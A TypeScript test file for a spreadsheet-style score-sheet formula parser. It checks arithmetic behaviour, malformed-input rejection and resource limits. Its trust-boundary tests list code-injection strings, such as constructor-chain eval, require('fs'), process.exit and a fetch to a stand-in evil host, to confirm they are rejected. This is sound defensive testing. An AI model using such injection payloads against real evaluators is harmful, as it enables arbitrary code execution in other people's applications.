import { describe, expect, it } from "vitest";
import {
  applyFormulas,
  evalFormula,
  MAX_FUNCTION_ARGS,
  MAX_FORMULA_LENGTH,
  MAX_PARSE_DEPTH,
  type FormulaEval,
} from "./scoreSheetCalculations";
import { validateFormula } from "./scoreSheetValidators";

/**
 * Score-sheet formulas are written by an assistant and evaluated in the student-visible sheet.
 * They used to be executed with `new Function` — arbitrary JS that the formula author controlled.
 * The evaluator now runs a strict, fixed grammar (col refs, arithmetic, comparisons, SUM/MIN/MAX/IF)
 * through a tokenizer + recursive-descent parser that consumes the WHOLE input, so malformed or
 * hostile formulas are rejected instead of partially evaluated. The trust-boundary tests below are
 * the point of the file; the behaviour tests exist so tightening the grammar cannot quietly break
 * the documented syntax (`col7 + col8`, `IF(col7<>"", col7, "")`, `SUM()`).
 */

const cols = { 7: 5, 8: 3 };

function value(result: FormulaEval): number {
  if (!result.ok) throw new Error("expected an ok result");
  return result.value;
}

function isError(result: FormulaEval): boolean {
  return !result.ok;
}

describe("evalFormula — behaviour", () => {
  it("adds two column references", () => {
    expect(value(evalFormula("col7 + col8", cols))).toBe(8);
  });

  it("supports operator precedence and parentheses", () => {
    expect(value(evalFormula("col7 + col8 * 2", cols))).toBe(11);
    expect(value(evalFormula("(col7 + col8) * 2", cols))).toBe(16);
  });

  it("supports unary minus and plus", () => {
    expect(value(evalFormula("-col7 + 10", cols))).toBe(5);
    expect(value(evalFormula("+col7 + 3", cols))).toBe(8);
  });

  it("handles a bare numeric literal", () => {
    expect(value(evalFormula("5.5", cols))).toBe(5.5);
  });

  it("returns the SUM of its arguments", () => {
    expect(value(evalFormula("SUM(col7, col8, 2)", cols))).toBe(10);
  });

  it("returns MIN/MAX of its arguments", () => {
    expect(value(evalFormula("MIN(col7, col8)", cols))).toBe(3);
    expect(value(evalFormula("MAX(col7, col8)", cols))).toBe(5);
  });

  it("treats col <> \"\" as a non-empty check (documented IF idiom)", () => {
    expect(value(evalFormula('IF(col7<>"", col7, "")', cols))).toBe(5);
    expect(value(evalFormula('IF(col9<>"", col9, "")', cols))).toBe(0);
  });

  it("evaluates comparison operators in IF conditions", () => {
    expect(value(evalFormula("IF(col7 >= col8, col7, col8)", cols))).toBe(5);
    expect(value(evalFormula("IF(col7 < col8, col7, col8)", cols))).toBe(3);
  });

  it("keeps legacy single-`=` equality in conditions", () => {
    expect(value(evalFormula("IF(col7 = 5, 1, 0)", cols))).toBe(1);
    expect(value(evalFormula("IF(col7 = col8, 1, 0)", cols))).toBe(0);
  });

  it("distinguishes a valid numeric zero from a parse error", () => {
    expect(value(evalFormula("0", cols))).toBe(0);
    expect(value(evalFormula("col7 - col7", cols))).toBe(0);
    expect(value(evalFormula('""', cols))).toBe(0);
    expect(isError(evalFormula("", cols))).toBe(true);
    expect(isError(evalFormula("col7 @@@ col8", cols))).toBe(true);
  });
});

describe("evalFormula — strict parsing rejects malformed input", () => {
  it.each([
    "(1 + 2",
    "1 + )",
    "1 2",
    "1.2.3",
    "SUM(1,2)junk",
    "1 + (2))",
    "1 + 2 +",
    "* 3",
    "col7 +",
    "5.",
    ".5",
    "1abc",
    "SUM(1",
    "IF(1,2)",
    "IF(1,2,3,4)",
    "col7 <>\">x\"",
    "SUM(1;2)",
    "1 2 3",
  ])("rejects %s", (formula) => {
    expect(isError(evalFormula(formula, cols))).toBe(true);
  });
});

describe("evalFormula — resource limits", () => {
  it("accepts a formula at exactly the maximum length", () => {
    const formula = "1" + " ".repeat(MAX_FORMULA_LENGTH - 1);
    expect(formula.length).toBe(MAX_FORMULA_LENGTH);
    expect(value(evalFormula(formula, cols))).toBe(1);
  });

  it("rejects a formula past the maximum length", () => {
    const formula = "1" + " ".repeat(MAX_FORMULA_LENGTH);
    expect(formula.length).toBe(MAX_FORMULA_LENGTH + 1);
    expect(isError(evalFormula(formula, cols))).toBe(true);
  });

  it("accepts parens nested to exactly the maximum depth", () => {
    const parens = MAX_PARSE_DEPTH - 1;
    const formula = "(".repeat(parens) + "1" + ")".repeat(parens);
    expect(value(evalFormula(formula, cols))).toBe(1);
  });

  it("rejects parens nested past the maximum depth", () => {
    const parens = MAX_PARSE_DEPTH;
    const formula = "(".repeat(parens) + "1" + ")".repeat(parens);
    expect(isError(evalFormula(formula, cols))).toBe(true);
  });

  it("accepts a function call with exactly the maximum argument count", () => {
    const args = Array.from({ length: MAX_FUNCTION_ARGS }, () => "1").join(",");
    expect(value(evalFormula(`SUM(${args})`, cols))).toBe(MAX_FUNCTION_ARGS);
  });

  it("rejects a function call past the maximum argument count", () => {
    const args = Array.from({ length: MAX_FUNCTION_ARGS + 1 }, () => "1").join(",");
    expect(isError(evalFormula(`SUM(${args})`, cols))).toBe(true);
  });

  it("rejects an oversized token stream", () => {
    const formula = "1+1".repeat(300);
    expect(isError(evalFormula(formula, cols))).toBe(true);
  });
});

describe("evalFormula — trust boundary", () => {
  it.each([
    "col7; alert(1)",
    "col7; (() => { globalThis.__pwned = true; return 1 })()",
    "String.constructor('alert(1)')()",
    "constructor.constructor('return 1')()",
    "process.exit(0)",
    "require('fs')",
    "fetch('https://evil.test/x')",
    "col7.toString()",
  ])("treats %s as data, not code", (formula) => {
    globalThis.__pwned = false;
    const result = evalFormula(formula, cols);
    expect(globalThis.__pwned).toBe(false);
    // The formula must not execute: it is rejected (ok:false), or reduces to 0/5 from col7.
    expect(result.ok === false || result.value === 0 || result.value === 5).toBe(true);
  });

  it("never throws, whatever the formula contains", () => {
    expect(() => evalFormula("col7; throw new Error('boom')", cols)).not.toThrow();
    expect(() => evalFormula("(() => { throw new Error('x') })()", cols)).not.toThrow();
    expect(() => evalFormula("(".repeat(5000) + "1", cols)).not.toThrow();
  });

  it("applyFormulas leaves a hostile formula's cell blank instead of running it", () => {
    globalThis.__pwned = false;
    const result = applyFormulas(
      { 1: "5" },
      [
        { id: 1, type: "number", formula: "" },
        { id: 2, type: "formula", formula: "col1; (() => { globalThis.__pwned = true })()" },
      ],
    );
    expect(globalThis.__pwned).toBe(false);
    // Rejected: the cell is left blank, never a misleading 0.
    expect(result[2]).toBe("");
  });

  it("applyFormulas computes and rounds a real formula", () => {
    const result = applyFormulas(
      { 1: "71.21000000000001", 2: "1" },
      [
        { id: 1, type: "number", formula: "" },
        { id: 2, type: "number", formula: "" },
        { id: 3, type: "formula", formula: "col1 + col2" },
      ],
    );
    expect(result[3]).toBe("72.21");
  });

  it("applyFormulas renders a valid numeric zero as 0, not blank", () => {
    const result = applyFormulas(
      { 1: "5" },
      [
        { id: 1, type: "number", formula: "" },
        { id: 2, type: "formula", formula: "col1 - col1" },
      ],
    );
    expect(result[2]).toBe("0");
  });
});

describe("validateFormula", () => {
  it("returns null for a valid formula", () => {
    expect(validateFormula("col7 + col8", [7, 8])).toBeNull();
  });

  it("rejects malicious input", () => {
    expect(validateFormula("col7; alert(1)", [7])).not.toBeNull();
    expect(validateFormula("String.constructor('alert(1)')()", [7])).not.toBeNull();
  });

  it.each([
    "(1 + 2",
    "1.2.3",
    "SUM(1,2)junk",
    "1 2",
  ])("rejects malformed input %s", (formula) => {
    expect(validateFormula(formula, [7])).not.toBeNull();
  });

  it("rejects an oversized formula", () => {
    expect(validateFormula("1" + " ".repeat(MAX_FORMULA_LENGTH), [7])).not.toBeNull();
  });

  it("keeps the empty and missing-column checks", () => {
    expect(validateFormula("", [7])).not.toBeNull();
    expect(validateFormula("col99", [7])).not.toBeNull();
  });
});
